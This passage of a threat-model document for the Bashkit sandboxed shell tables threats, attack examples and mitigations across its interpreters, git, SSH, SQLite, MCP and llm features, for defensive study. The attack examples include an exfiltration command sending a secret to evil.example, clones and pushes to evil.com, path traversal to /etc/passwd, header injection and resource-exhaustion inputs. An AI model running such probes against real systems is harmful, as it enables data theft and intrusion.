| Invalid UTF-8 line input panics (TM-INT-010) | `read`/`select` apply a lossy-text newline offset to raw pipeline bytes | Line consumers find and split newlines in the authoritative byte buffer | **MITIGATED** |
| Command resolver panic (TM-INT-011) | Unresolved command name triggers a panic in embedder resolver code | `catch_unwind` wrapper and sanitized shell error | **MITIGATED** |
| C runtime callback lifetime (TM-INT-012) | A delayed reply targets a later request, or callback reentry blocks a locked handle | Owned calls, copied bounded JSON and one-shot revocable execution leases reject stale replies; callback-enabled handles return BUSY for concurrent blocking access. Hosts must preserve code/user-data lifetime and free calls without racing use | **MITIGATED** |
| Interop FFI type confusion, pointer/length UB, or C ABI unwind (TM-INT-013) | Untrusted JS `External` passed to `FileSystem.fromExternal()`, oversized/misaligned FFI slices, or Rust panic crossing `extern "C"` | N-API `External` handles require `BASHKIT_FS_ABI_NAPI_TYPE_TAG` via `napi_check_object_type_tag`; interop ABI validates alignment and `<= isize::MAX` lengths and wraps every `extern "C"` callback in `catch_unwind` | **MITIGATED** |
| Java callback or guest trap leaves the instance mid-call (TM-INT-014) | A hook, command or `HttpTransport` throws or returns `null`, or Bashkit traps, and the failure unwinds through the Wasm instance | Callback failures cancel or fail the request, and a hook's exception text stays on the host; anything still unwinding, and any failed access to guest memory, marks the `Bash` aborted, and later calls throw `IllegalStateException` | **MITIGATED** |
| Add-on command handle type confusion (TM-INT-015) | A value in `commands` that is no command handle, a handle of another version, a panic in the add-on, or a call after the command ended | Capsule name and Node-API type tag, version and pointer checks, `catch_unwind` at every entry point, late calls fail with `Cancelled`. An add-on is host code | **MITIGATED** |

**Panic Recovery:**

All builtins (both built-in and custom) are wrapped with panic catching:

```text
If a builtin panics, the script continues with a sanitized error.
The panic message is NOT exposed (may contain sensitive data).
Output: "bash: <command>: builtin failed unexpectedly"
```

**Error Message Safety:**

Error messages never expose:
- Stack traces or call stacks
- Memory addresses
- Real filesystem paths (only virtual paths)
- Panic messages that may contain secrets

### Logging Security (TM-LOG-*)

When the `logging` feature is enabled, Bashkit emits structured logs. Security features
prevent sensitive data leakage:

| Threat | Attack Example | Mitigation | Status |
|--------|---------------|------------|--------|
| Secrets in logs (TM-LOG-001) | Log `$PASSWORD` value | Env var redaction | MITIGATED |
| Script leak (TM-LOG-002) | Log script with embedded secrets | Script content disabled by default | MITIGATED |
| URL credentials (TM-LOG-003) | Log `https://user:pass@host` | URL credential redaction | MITIGATED |
| API key leak (TM-LOG-004) | Log JWT or API key values | Entropy-based detection | MITIGATED |
| Log injection (TM-LOG-005) | Script with `\n[ERROR]` | Newline escaping | MITIGATED |
| Control char injection (TM-LOG-006) | ANSI escapes in logs | Control char filtering | MITIGATED |
| Log flooding (TM-LOG-007) | Excessive script output | Value truncation | MITIGATED |
| Large value DoS (TM-LOG-008) | Log very long strings | `max_value_length` limit (200) | MITIGATED |

**Logging Configuration:**

```rust,ignore
use bashkit::{Bash, LogConfig};

// Default: secure (redaction enabled, script content hidden)
let bash = Bash::builder()
    .log_config(LogConfig::new())
    .build();

// Add custom redaction patterns
let bash = Bash::builder()
    .log_config(LogConfig::new()
        .redact_env("MY_CUSTOM_SECRET"))
    .build();
```

**Warning:** Do not use `LogConfig::unsafe_disable_redaction()` or
`LogConfig::unsafe_log_scripts()` in production.

## Parser Depth Protection

The parser includes multiple layers of depth protection to prevent stack overflow
attacks:

1. **Configurable depth limit** (`max_ast_depth`, default 100): Controls maximum nesting
   of compound commands (if/for/while/case/subshell) and substitutions.

2. **Hard cap** (`HARD_MAX_AST_DEPTH = 100`): Even if the caller configures a higher
   `max_ast_depth`, the parser clamps it to 100. This prevents misconfiguration from
   causing stack overflow.

3. **Child parser inheritance** (TM-DOS-021): When parsing `$(...)` or `<(...)`,
   each substitution consumes one level of the enclosing AST depth. Command
   substitution child parsers inherit the same ceiling, remaining fuel, execution
   budget, and timeout origin, and stay heap-owned while parsing. Nonrecursive
   parameter parsing and AST assembly run outside recursive frames, keeping the
   unchanged hard ceiling safe on default 2 MiB Rust test-thread stacks.

4. **Arithmetic depth limit** (TM-DOS-026): The arithmetic evaluator (`$((expr))`)
   has its own depth limit (`MAX_ARITHMETIC_DEPTH = 50`) to prevent stack overflow
   from deeply nested parenthesized expressions.

5. **Parser fuel** (`max_parser_operations`, default 100K): Independent of depth,
   limits total parser work to prevent CPU exhaustion.

### Python / Monty Security (TM-PY-*)

The `python`/`python3` builtins embed the Monty Python interpreter with VFS bridging.
Python `pathlib.Path` and `open()` operations are bridged to Bashkit's virtual filesystem.

| Threat | Attack Example | Mitigation | Status |
|--------|---------------|------------|--------|
| Infinite loop (TM-PY-001) | `while True: pass` | Monty time limit (30s) | MITIGATED |
| Memory exhaustion (TM-PY-002) | Large allocation | Monty max_memory (64MB) read from the per-run allocator meter, also caps collected `print` output | MITIGATED |
| Stack overflow (TM-PY-003) | Deep recursion | Monty max_recursion (200) | MITIGATED |
| Shell escape (TM-PY-004) | `os.system()` | Monty has no os.system/subprocess | MITIGATED |
| Real FS access (TM-PY-005) | `open()` | VFS bridge opens only Bashkit VFS files | MITIGATED |
| Error info leak (TM-PY-006) | Errors go to stdout | Errors go to stderr, not stdout | MITIGATED |
| Real FS read (TM-PY-015) | `Path.read_text()` | VFS bridge reads only from Bashkit VFS | MITIGATED |
| Real FS write (TM-PY-016) | `Path.write_text()` | VFS bridge writes only to Bashkit VFS | MITIGATED |
| Path traversal (TM-PY-017) | `../../etc/passwd` | VFS path normalization | MITIGATED |
| Bash/Python VFS isolation (TM-PY-018) | Cross-tenant access | Shared VFS by design; no cross-tenant | MITIGATED |
| Crash on missing file (TM-PY-019) | Missing file panic | FileNotFoundError raised, not panic | MITIGATED |
| Network access (TM-PY-020) | Socket/HTTP | Monty has no socket/network module | MITIGATED |
| VFS mkdir escape (TM-PY-021) | mkdir outside VFS | mkdir operates only in VFS | MITIGATED |
| VM crash (TM-PY-022) | Malformed input | Parser depth limit + resource limits | MITIGATED |
| Shell injection (TM-PY-023) | deepagents.py f-strings | Use shlex.quote() | **MITIGATED** |
| Heredoc escape (TM-PY-024) | Content contains delimiter | Random delimiter | **MITIGATED** |
| GIL deadlock (TM-PY-025) | execute_sync holds GIL | py.allow_threads() | **MITIGATED** |
| Config lost on reset (TM-PY-026) | reset() drops limits | Preserve config | **MITIGATED** |
| JSON recursion (TM-PY-027) | Nested dicts overflow stack | Add depth limit | **MITIGATED** |
| BashTool.reset() drops config (TM-PY-028) | reset() removes limits | Preserve config (match PyBash) | **MITIGATED** |
| Silent failure masks script errors (TM-PY-007) | Syntax error swallowed | Syntax errors return a non-zero exit code | MITIGATED |
| Exit-code spoofing across py/bash (TM-PY-008) | `sys.exit(N)` | Propagates N to bash `$?` | MITIGATED |
| Degenerate input crash (TM-PY-009) | `python -c ''` | Empty code fails gracefully with an error | MITIGATED |
| Error text leaks into pipeline (TM-PY-010) | Traceback into stdout | Tracebacks stay on stderr | MITIGATED |
| Command-subst captures diagnostics (TM-PY-011) | `$(python …)` grabs stderr | Captures stdout only | MITIGATED |
| Shell escape via `eval`/`exec` (TM-PY-012) | `eval("os.system(...)")` | Monty has no `os.system`/`subprocess`; eval'd code stays in the interpreter | MITIGATED |
| Unknown CLI options smuggle behavior (TM-PY-013) | Unknown `python` flag | Rejected with exit 2 | MITIGATED |
| Escapes Bashkit resource limits (TM-PY-014) | Bypass caps via Python | `ExecutionLimits` apply like any builtin | MITIGATED |
| Host clock disclosure (TM-PY-029) | `datetime.now()` exposes host time/timezone | Fixed virtual clock (2024-01-01) and zero sleep via Monty `OsPolicy` | FIXED |
| GIL deadlock/exit crash via async callback (TM-PY-030) | Private-loop dispatch holds the GIL during teardown | Deterministic teardown: detach around dispatch, cancel in-flight callbacks, no attach at finalization | FIXED |
| ContextVar capture may include sensitive state (TM-PY-031) | `copy_context()` snapshots all caller ContextVars | Accepted: same semantics as `asyncio.Task` inheritance; caller controls what is set | ACCEPTED |
| Cross-tenant memory accounting / process abort (TM-PY-032) | One tenant's allocations count against another, or Monty's allocator aborts the process | Per-run meter fed by `bashkit::MeteredAllocator` through the forked memory probe; never aborts; `python3` fails closed without it | MITIGATED |
| ReDoS via `re` (TM-PY-033) | Catastrophic backtracking pattern | Linear-time engine for plain patterns, backtrack cap (`re.PatternError`) for fancy ones, time limit for match loops | MITIGATED |
| Uninterruptible VM loop (TM-PY-034) | Tight loop ignores cancellation or shared budget | Forked checkpoint hook runs the request `ExecutionBudget` check inside the VM | MITIGATED |
| Shared-graph expansion in host conversion (TM-PY-035) | `x = [x, x]` repeated, then returned to the host | Every converter walks Monty values with a node cap | MITIGATED |
| Host-call loop outruns the time limit (TM-PY-036) | `while True:` around a cheap file write; Monty's clock pauses on host calls and the VM never yields the thread | Wall-clock deadline and an executor yield at every host call | MITIGATED |
| Shared-graph walk outlives time limit (TM-PY-037) | `x = [x, x]` repeated, then `repr` or `==` inside Python | Forked tracker counts every amortized check and every recursion step on one tick, so recursive walks still check time | MITIGATED |
| Huge `json.dumps` indent (TM-PY-038) | `json.dumps(x, indent=10**12)` or a huge separator inside Python | Indent size and every separator/indent write are checked against the memory limit (`MemoryError`) | MITIGATED |
| CPU-bound Python run holds a shared worker thread (TM-PY-039) | `while True: pass` with no host calls; the run yields only at host calls | Per-run cap (profile 30 s, Hardened 10 s; Python `timeout_seconds`, Node `timeoutMs`, C `timeout_ms`, CLI `--timeout`) plus the execution deadline. Hosts that raise `timeout_seconds` accept a longer hold. TypeScript uses separate native admission (TM-TS-028) | ACCEPTED |
| VFS module imports (TM-PY-040) | `import x` runs a `.py` file planted in a searched VFS directory; import loops amplify host reads; a VFS `json.py` shadows a bundled module | Off by default (`PythonLimits::vfs_imports`); VFS-only bounded reads; bundled modules always win; per-run caps on modules, module size and searches; import-time code under the normal VM limits; no cross-run or cross-tenant module cache | MITIGATED |
| Binary write at an offset (TM-PY-041) | `f.seek(10**12); f.write(b'x')` asks for a file of zeros | A write past the end of the file raises `NotImplementedError`; other writes use the bounded VFS read and the file size limits | MITIGATED |

**Architecture:**

```text
Python code → Monty VM → OsCall pause → Bashkit VFS bridge → resume
```

Monty runs directly in the host process. Resource limits (memory, time,
recursion) are enforced by Monty's own runtime. All VFS operations are
bridged through the host process, Python code never touches the real filesystem.

### CPython WebAssembly Security (TM-PY-CPY-*)

The `cpython` feature runs real CPython 3.14 as a `wasm32-wasip1` guest on
Wasmtime's Pulley interpreter (or optional `cpython-native` Cranelift build).
CPython itself is treated as untrusted: guest crashes, memory growth, and
crafted inputs stay contained within the per-call WASI instance.

| Threat | Attack Example | Mitigation | Status |
|--------|---------------|------------|--------|
| Host filesystem access (TM-PY-CPY-001) | Absolute paths, `..`, `/proc`, or symlinks targeting host files | Only the VFS is reachable; paths clamp at `/`; symlinks resolve inside the VFS only and `lstat` reports links | MITIGATED |
| Stdlib tampering or shadowing (TM-PY-CPY-002) | Modifying stdlib files or shadowing modules next to the zip | Stdlib zip is a read-only host overlay; tenant files next to it are not on `sys.path`; preloaded modules come from the snapshot | MITIGATED |
| Network, process, thread, or native-code escape (TM-PY-CPY-003) | Raw sockets, subprocess, threads, `ctypes`, or dynamic loading | No socket/process/thread/`ctypes` imports; sockets return `ENOTSUP`; HTTP flows only through `bashkit.http_request` → `HttpClient` (allowlist, SSRF precheck, hooks, signing, response cap) and fails closed when no network is configured | MITIGATED |
| CPU exhaustion (TM-PY-CPY-004) | Busy loops, swallowed exceptions, or long sleeps | Fuel-driven async yields check the call deadline and request `ExecutionBudget` on every poll; sleeps never pass the deadline | MITIGATED |
| Memory exhaustion (TM-PY-CPY-005) | Guest heap growth or large host-side file buffers | Store limiter caps linear memory (`MemoryError`); open-file buffers share the budget; writes check growth before copying; VFS limits apply | MITIGATED |
| Output and descriptor floods (TM-PY-CPY-006) | Unbounded stdout/stderr writes or opening thousands of files | `max_output` cap enforced during direct copies with truncation marker; 1024 fds per call | MITIGATED |
| Guest crash takes down host (TM-PY-CPY-007) | C abort, deep recursion, or parser bomb | Traps end only that call (exit 1, Display-only message); instance discarded; shell continues | MITIGATED |
| State leak across calls or tenants (TM-PY-CPY-008) | Global variables, env vars, or PRNG state persisting between calls | Fresh instance per call from a copy-on-write snapshot; per-`Bash` VFS; only exported variables reach `os.environ`; `random` re-seeded per call | MITIGATED |
| Internal shapes leak via errors (TM-PY-CPY-009) | Trap or host errors exposing Rust Debug shapes or driver frames | Trap and host errors formatted via `Display`, capped at 512 bytes; driver frames stripped from tracebacks (TM-INF-022) | MITIGATED |
| Predictable `hash()` within a call (TM-PY-CPY-010) | Hash-collision DoS against a single call's dicts | Hash flooding is bounded by the call's CPU and memory limits and affects only that call | ACCEPTED |
| Native JIT/AOT codegen bug (TM-PY-CPY-011) | Code-generation bug in opt-in `cpython-native` breaks wasm isolation | Opt-in only (default Pulley executes no generated machine code); Cranelift AOT output uses explicit bounds checks and W^X code memory; security and fuzz-derived suites run on both builds | MITIGATED |
| HTTP bridge abuse (TM-PY-CPY-012) | Request smuggling/retargeting (CRLF, `Host`, odd methods), reading injected credentials, request floods, hanging calls | Host validates method, URL/header caps, token names, and CR/LF/NUL before dispatch and drops host-owned headers; credentials are injected host-side only; `max_http_requests` checked before decoding; timeouts capped by call deadline; errors Display-only (<= 512 bytes) | MITIGATED |
| Vulnerable Wasmtime/Cranelift runtime (TM-PY-CPY-013) | Crafted guest exploits a Wasmtime/Cranelift CVE to corrupt or panic the host | Patched Wasmtime line pinned for both snapshot compilation and execution; enforced by dependency advisory gates and `cpython_security_tests` | MITIGATED |

### MCP Filesystem Security (TM-MCP-*)

Feature `mcpfs` (off by default) mounts MCP servers as a read-only tree with
the [openai/mcpfs](https://github.com/openai/mcpfs) interface. Servers are
untrusted; see the [mcpfs guide](./mcpfs.md).

| Threat | Attack Example | Mitigation | Status |
|--------|---------------|------------|--------|
| Catalog names escape the mount (TM-MCP-001) | Tool named `../../etc/x` or resource URI with `..` segments | mcpfs name encoding: no `/`, NUL, `.`/`..` components; overlong names hashed | MITIGATED |
| Catalog or cache exhaustion (TM-MCP-002) | Server lists millions of tools or huge schemas | `McpLimits` per mount: nodes, catalog bytes, cache entries and bytes | MITIGATED |
| Oversized tool arguments (TM-MCP-003) | `tool --value "$(huge)"` | 8 MiB argument cap (mcpfs) | MITIGATED |
| Stuck server (TM-MCP-004) | Server never answers `tools/call` | Timeout min(5 s, `exec` deadline); discovery bounded by `exec` timeout | MITIGATED |
| Credential leakage (TM-MCP-005) | Script reads the MCP bearer token | Credential injection below the sandbox; tokens never in VFS/env/argv | MITIGATED |
| Cross-tenant leakage (TM-MCP-006) | Tenant B calls tenant A's tool path | Mounts, sessions and caches are per `Bash` | MITIGATED |
| Server-driven actions (TM-MCP-007) | Server asks the client for sampling or roots | No client capabilities advertised | MITIGATED |
| Egress bypass (TM-MCP-008) | Mount pointing at an internal URL | Requests go through the instance `HttpClient` allowlist | MITIGATED |
| Writes into the mount (TM-MCP-009) | `echo x > /mcp/tools/t` | Read-only filesystem | MITIGATED |
| `mcpfs invoke` on arbitrary paths (TM-MCP-010) | `mcpfs invoke /etc/passwd '{}'` | Only tool nodes of this instance's mounts | MITIGATED |
| Subscription passes the host gate (TM-MCP-011) | `events/mail.received/subscribe` where tool calls need approval | `before_mcp_call` sees it as `events/<type>` | MITIGATED |
| Forged control lines (TM-MCP-012) | Event with `"type":"terminated"` or line breaks | One JSON line per event, `type` reserved | MITIGATED |
| Endless event stream (TM-MCP-013) | Server sends without pause, or one event without end | Backpressure, size and interval bounds, execution budget, `exec` deadline | MITIGATED |
| Header injection (TM-MCP-014) | `--region $'a\r\nX: 1'` for an argument sent as a header | Token-only names, Base64 values | MITIGATED |

### llm Command Security (TM-LLM-*)

Applies only to hosts that register the opt-in `llm` command from `contrib/llm`.
See [the guide](https://bashkit.sh/docs/llm-command/).

| Threat | Attack Example | Mitigation | Status |
|--------|---------------|------------|--------|
| Key or host name leakage (TM-LLM-001) | Script provokes a provider error to read the API key | The host makes the providers; error text is scrubbed, the full error goes only to the host | MITIGATED |
| Egress through the provider (TM-LLM-002) | `llm -a https://evil.example/?d=$secret hi` | URLs are refused; content is sent inline | MITIGATED |
| Unbounded spending (TM-LLM-003) | `while :; do llm hi; done` | `LlmLimits`: total calls and tokens, sizes and time of each call | MITIGATED |
| Unapproved model (TM-LLM-004) | Script writes an alias for an expensive model | `allow_models` is checked on the resolved model | MITIGATED |
| Crafted command files (TM-LLM-005) | `llm -t ../../secret`, a forged log entry | Names are checked before they become paths; files are parsed as data | MITIGATED |

### SQLite Security (TM-SQL-*)

The `sqlite`/`sqlite3` builtins embed Turso's pure-Rust SQLite-compatible engine.
This is experimental and **opt-in for now**. Library callers must enable the
`sqlite` feature, register the builtin with `.sqlite()` or `.sqlite_with_limits(...)`,
and set `BASHKIT_ALLOW_INPROCESS_SQLITE=1` before SQL executes. Without the
runtime opt-in, registered commands fail closed with a disabled error.

SQLite database files live in Bashkit's virtual filesystem, or in `:memory:`.
The default backend loads and flushes database bytes through the VFS at command
boundaries; the VFS backend implements Turso's IO trait over `Arc<dyn FileSystem>`.
Both paths are tested so SQL cannot intentionally read host files.

| Threat | Attack Example | Mitigation | Status |
|--------|---------------|------------|--------|
| BETA engine execution (TM-SQL-001) | `sqlite :memory: 'SELECT 1'` without opt-in | Feature + builder registration + runtime opt-in gate | MITIGATED |
| Host FS escape (TM-SQL-002) | Open `/etc/passwd` as a database | All paths resolve through Bashkit VFS | MITIGATED |
| Large SQL input (TM-SQL-003) | Multi-MB SQL script | `max_script_bytes` | MITIGATED |
| Huge result set (TM-SQL-004) | Query returns millions of rows | `max_rows_per_query` | MITIGATED |
| Huge DB file (TM-SQL-005) | Load or grow oversized `.sqlite` file | `max_db_bytes` on both backends | MITIGATED |
| Wall-clock burn (TM-SQL-005a) | Expensive query/CTE | Per-step deadline + interrupt | MITIGATED |
| Statement flood (TM-SQL-005b) | Millions of `;` statements | `max_statements` | MITIGATED |
| Binary truncation (TM-SQL-006) | BLOB contains NUL bytes | `Vec<u8>` values, tested round-trip | MITIGATED |
| CSV injection/escape failure (TM-SQL-007) | Blob/text contains separator | RFC-4180 quoting | MITIGATED |
| Recursive `.read` (TM-SQL-008) | Script `.read`s itself | `MAX_DOT_READ_DEPTH` | MITIGATED |
| Cross-database access (TM-SQL-009) | `ATTACH DATABASE '/tmp/x'` | `ATTACH`/`DETACH` rejected by policy | MITIGATED |
| Dangerous PRAGMAs (TM-SQL-010) | `PRAGMA main."cache_size"=...` | Default `pragma_deny` list, including quoted/schema-qualified names | MITIGATED |
| Host path errors (TM-SQL-011) | Upstream error includes `/rustc/...` | Sanitizer strips host path annotations | MITIGATED |
| `VACUUM INTO` host write (TM-SQL-012) | `VACUUM INTO '/etc/x'` | `VACUUM` rejected by policy | MITIGATED |
| `.dump` output flood (TM-SQL-013) | `.dump` of many tables, each under the cap | One output cap for the whole dump, checked per chunk | MITIGATED |
| Unbounded work inside one engine step (TM-SQL-014) | `WITH RECURSIVE r(n) AS (SELECT 1 UNION ALL SELECT n+1 FROM r) SELECT count(*) FROM r` | VM progress handler charges the execution budget every 1024 instructions and interrupts on deadline/budget breach | MITIGATED |

Black-box coverage drives `Bash::exec` through
`tests/integration/sqlite_integration_tests.rs` and `tests/integration/sqlite_security_tests.rs`.
White-box coverage in `builtins/sqlite/tests.rs` exercises parser, policy,
formatter, sanitizer, backend, and dot-command internals directly.
Exploratory probing found and fixed two policy/limit gaps: quoted
schema-qualified PRAGMAs bypassed the deny list, and VFS-backed databases did
not honor custom `max_db_bytes` while growing.

### Git Security (TM-GIT-*)

`git` is the crate `bashkit-git`. It works on real repositories, on the virtual
filesystem, and reaches servers only through the shell's HTTP client. Repositories
and servers are untrusted input.

| Threat | Attack Example | Mitigation | Status |
|--------|---------------|------------|--------|
| Unauthorized clone (TM-GIT-001) | `git clone https://evil.com/repo` | Every request goes through the shell's `HttpClient`, with its allowlist and private address checks | MITIGATED |
| Host identity leak (TM-GIT-002) | Commit reveals the name or email of the host's user | Identity comes from the script or `Git::author`, else it is an error | MITIGATED |
| Host git config access (TM-GIT-003) | Read ~/.gitconfig | All files through the VFS; `$HOME` is the shell's | MITIGATED |
| Credential theft (TM-GIT-004) | Read the host's credential store | Same. Hosts add secrets with credential injection, outside the script's reach | MITIGATED |
| Repository escape (TM-GIT-005) | `git clone` outside VFS | All paths in VFS | MITIGATED |
| Large repo clone (TM-GIT-006) | Clone huge repository | `HttpLimits::max_response_bytes`, FS limits, timeout | MITIGATED |
| Many git objects (TM-GIT-007) | Create millions of git objects | `max_file_count` FS limit | MITIGATED |
| Deep history (TM-GIT-008) | Very long commit history | Every commit read is a step of the work budget; output limit | MITIGATED |
| Large pack files (TM-GIT-009) | Huge .git/objects/pack | `max_file_size` FS limit; packs are read in parts | MITIGATED |
| Push to unauthorized remote (TM-GIT-010) | `git push https://evil.com` | As TM-GIT-001 | MITIGATED |
| Fetch from unauthorized remote (TM-GIT-011) | `git fetch https://evil.com` | As TM-GIT-001; also for each redirect | MITIGATED |
| SSH key access (TM-GIT-012) | Use host SSH keys | No SSH transport | MITIGATED |
| Git protocol bypass (TM-GIT-013) | `git://`, `ext::` | No other transports; `ext::` is refused | MITIGATED |
| Ref name injection (TM-GIT-014) | `git branch ../../config` writes `.git/config` | `refs.rs::valid_name` before a name becomes a path | MITIGATED |
| Terminal escapes in names and messages (TM-GIT-015) | `git log` of a commit with escapes | As real git prints them: messages raw, paths quoted. Text of servers is cleaned. See TM-INJ-008 | CALLER RISK |
| Destruction of a real repository (TM-GIT-016) | A command that is cut off by a limit while it writes | Files are written aside and renamed, objects before references | MITIGATED |
| Compression bomb (TM-GIT-017) | An object or a chain of deltas that unfolds to gigabytes | The size is known from the header and checked against `max_object_bytes` first, inflating stops there, chains are bounded, and all kept bytes are leased | MITIGATED |
| Forged pack from a server (TM-GIT-018) | Wrong checksum, wrong names, missing bases | The whole pack is checked before a reference points to it, and names are computed here | MITIGATED |
| Pattern blowup (TM-GIT-019) | `.gitignore` with many `*`, regular expressions | Linear memory and at most pattern times text steps; the `regex` crate | MITIGATED |
| Ref names of a remote that leave the directory (TM-GIT-020) | A server advertises `refs/heads/../../config` | Same check as TM-GIT-014 | MITIGATED |
| SHA-1 collision (TM-GIT-021) | Two objects of one name | `sha1-checked` detects the known attacks, as git does | MITIGATED |
| Files outside of the working tree (TM-GIT-022) | Entries `..`, `.git`, `.GIT`, `git~1`, or a file below a symbolic link; the same in patches and in the index | `index.rs::safe_path` for every entry; writes never pass through a link | MITIGATED |
| Malformed answers of a server (TM-GIT-023) | Lengths that lie | Lengths are checked against what arrived; nothing is allocated from one | MITIGATED |
| A password goes to another server (TM-GIT-024) | A redirect to a host of the attacker | Passwords and cookies are dropped when scheme, host or port change | MITIGATED |
| Work without end (TM-GIT-025) | A tree that contains itself many times over, a large diff | Every loop over repository data charges work, notices the deadline and yields to other tenants | MITIGATED |
| Output blowup by a format (TM-GIT-026) | `%<(2000000000)` and the like | A cap on the cells that a format pads | MITIGATED |
| Host git runs what a script left (TM-GIT-027) | A script with a writable mount of a host repository sets `.git/hooks/*` or `core.fsmonitor` in `.git/config`; git on the host runs it later | A writable mount gives these files away, with or without this command. Guides say to give untrusted scripts a clone of their own, or a read-only mount | CALLER RISK |

Hooks, aliases, editors and credential helpers that a repository names run as
commands of the shell, in the sandbox. A clone brings no hooks.

### SSH Security (TM-SSH-*)

The `ssh`/`scp`/`sftp` builtins (opt-in `ssh` feature) connect to remote hosts
through a sandboxed client. Connections are default-deny: callers must allowlist
each host via `SshConfig::allow(...)`, and credentials come only from the VFS,
never the host `~/.ssh/`.

| Threat | Attack Example | Mitigation | Status |
|--------|---------------|------------|--------|
| Unauthorized host access (TM-SSH-001) | Connect to arbitrary hosts | Host allowlist (default-deny) | MITIGATED |
| Credential leakage (TM-SSH-002) | Read host `~/.ssh/` keys | Keys from VFS only | MITIGATED |
| Session exhaustion (TM-SSH-003) | Open many concurrent sessions | Max concurrent sessions limit | MITIGATED |
| OOM via large response (TM-SSH-004) | Server sends huge output | Streaming size limit | MITIGATED |
| Connection hang (TM-SSH-005) | Server never responds, or a remote command hangs | Connection timeout, `exec` deadline and optional idle timeout; a lost connection exits 255 | MITIGATED |
| MITM via unverified host key (TM-SSH-006) | Attacker intercepts connection | Strict host key checking (default: on); CA-signed host certificates are always rejected in strict mode — configure the host's public key directly | MITIGATED |
| Non-standard port access (TM-SSH-007) | Connect to services on unexpected ports | Port allowlist | MITIGATED |
| Remote command injection (TM-SSH-008) | Inject via remote path in SCP | Shell-escape remote paths | MITIGATED |

### TypeScript / ZapCode Security (TM-TS-*)

The `typescript` feature embeds the ZapCode runtime. Scripts run under
wall-clock, memory, allocation, and stack-depth limits, and all filesystem
access is bridged through Bashkit's VFS, never the host filesystem.

| Threat | Attack Example | Mitigation | Status |
|--------|---------------|------------|--------|
| Infinite loop (TM-TS-001) | `while (true) {}` | ZapCode time limit (default 30s) | MITIGATED |
| Memory exhaustion (TM-TS-002) | Large allocation | `max_memory` (64MB) + `max_allocations` (1M) | MITIGATED |
| Stack overflow (TM-TS-003) | Deep recursion | `max_stack_depth` (512) | MITIGATED |
| Allocation bomb (TM-TS-004) | Many small objects | `max_allocations` (1M) | MITIGATED |
| Real filesystem read (TM-TS-005) | Read host files via VFS | VFS bridge reads only Bashkit VFS | MITIGATED |
| VFS write escape (TM-TS-006) | Write to host | VFS bridge writes only Bashkit VFS | MITIGATED |
| Path traversal (TM-TS-007) | `../../etc/passwd` | Paths resolved within sandbox | MITIGATED |
| Host `/tmp` escape (TM-TS-011) | Operations escape to host | All operations through Bashkit VFS | MITIGATED |
| Limit bypass (TM-TS-018) | Evade Bashkit caps via TS | Command budget still enforced | MITIGATED |
| Bash/TS VFS data corruption (TM-TS-008) | Cross-tenant VFS access | Shared VFS by design; no cross-tenant access | MITIGATED |
| Crash on missing file (TM-TS-009) | Open a missing file | Error string returned, not a panic | MITIGATED |
| VFS mkdir escape (TM-TS-010) | mkdir outside VFS | mkdir operates only in VFS | MITIGATED |
| Error info leak via stdout (TM-TS-012) | Errors to stdout | Errors go to stderr, not stdout | MITIGATED |
| Syntax error crashes host (TM-TS-013) | Malformed TS | Non-zero exit, error on stderr | MITIGATED |
| Exit code not propagated (TM-TS-014) | `process.exit(N)` | Exit code flows to bash `$?` | MITIGATED |
| Empty code crashes (TM-TS-015) | `ts -c ''` | Non-zero exit, error message | MITIGATED |
| Pipeline error leakage (TM-TS-016) | Errors into pipe | Errors on stderr, not passed to the pipe | MITIGATED |
| Unknown options accepted (TM-TS-017) | Unknown flag | Unknown flags return non-zero | MITIGATED |
| Command-subst captures errors (TM-TS-019) | `$(ts …)` grabs stderr | Only stdout captured | MITIGATED |
| Shell execution from TS (TM-TS-021) | `child_process` / exec globals | No process/subprocess/exec globals | MITIGATED |
| Script reads host filesystem (TM-TS-022) | Load a host script | Script file loaded via VFS | MITIGATED |
| Shebang line injection (TM-TS-023) | `#!...` header | Shebang stripped safely | MITIGATED |
| Deeply nested source aborts the host (TM-TS-024) | A few KB of `[[[...` or `1+1+...` overflows ZapCode's recursive parser/compiler | Nesting estimate rejects depth over 1000; ZapCode steps run on a 128 MiB-stack thread | MITIGATED |
| Huge `padStart`/`padEnd` aborts the host (TM-TS-025) | `'a'.padStart(2**40)` asks the allocator for ~1 TiB | Vendored ZapCode caps the target length at 10,000,000, like `repeat`; the run fails cleanly | MITIGATED |
| Memory growth past `max_memory` aborts the host (TM-TS-026) | Doubling a string or array, or joining/printing an array that shares one big string, until an allocation fails | A per-run meter stops the script once its heap passes `max_memory`; output-amplifying builtins size the result first; `ts` refuses to run without `MeteredAllocator` | MITIGATED |
| Host-call loop outruns the time limit (TM-TS-027) | `while (true) { await writeFile(...) }` resumes ZapCode's clock at every call | Wall-clock deadline checked at every host call; callbacks capped at the remaining time; the loop yields to the executor | MITIGATED |
| CPU-only VM step starves async workers (TM-TS-028) | Concurrent `while (true) {}` steps synchronously join dedicated 128 MiB-stack threads from Tokio workers | Run and join on the blocking pool; process-wide active-VM semaphore (default at most 4, configurable before first use); queue wait consumes the caller deadline and abandoned work retains its permit | MITIGATED |
| Host callback arguments exhaust memory (TM-TS-029) | Bindings allocate host values when converting TypeScript arguments | Check aggregate value count, UTF-8 string and key bytes, and nesting before dispatch | MITIGATED |
| Bash var expansion injection (TM-TS-020) | Unquoted `$VAR` expanded before TS runs | By design; use single quotes to prevent expansion | MITIGATED |

Per-threat coverage (TM-TS-001 … TM-TS-029), including error-isolation and
exit-code propagation cases, is also exercised by the `threat_ts_*` tests.

### Request Signing & Snapshot Integrity (TM-CRY-*, TM-SNAP-*)

The `bot-auth` request signer (Ed25519, RFC 9421) and the snapshot
serialization API both handle key material and integrity tags. The optional
`ssh` feature also brings in third-party RSA code, covered below.

| Threat | Attack Example | Mitigation | Status |
|--------|---------------|------------|--------|
| Private key recovery (TM-CRY-001) | Heap/core-dump inspection of the Ed25519 seed | `BotAuthConfig` zeroizes the seed in `Drop`; debug output redacts key material | MITIGATED |
| RSA timing sidechannel (TM-CRY-002) | A peer times RSA private-key operations during SSH public-key auth to recover the key (Marvin Attack, RUSTSEC-2023-0071) | `Cargo.lock` resolves `rsa` 0.10.0 (constant-time `crypto-bigint` arithmetic and PKCS#1 v1.5 implicit rejection; `RUSTSEC-2023-0071` patched in `>= 0.10.0`). Reachable only through the opt-in `ssh` feature; Ed25519 keys avoid RSA altogether | MITIGATED |
| Snapshot forgery (TM-SNAP-001) | Forge a valid digest using the public `BKSNAP01` tag | Keyed HMAC API (`to_bytes_keyed`/`from_bytes_keyed`) for tamper-evident snapshots | MITIGATED |
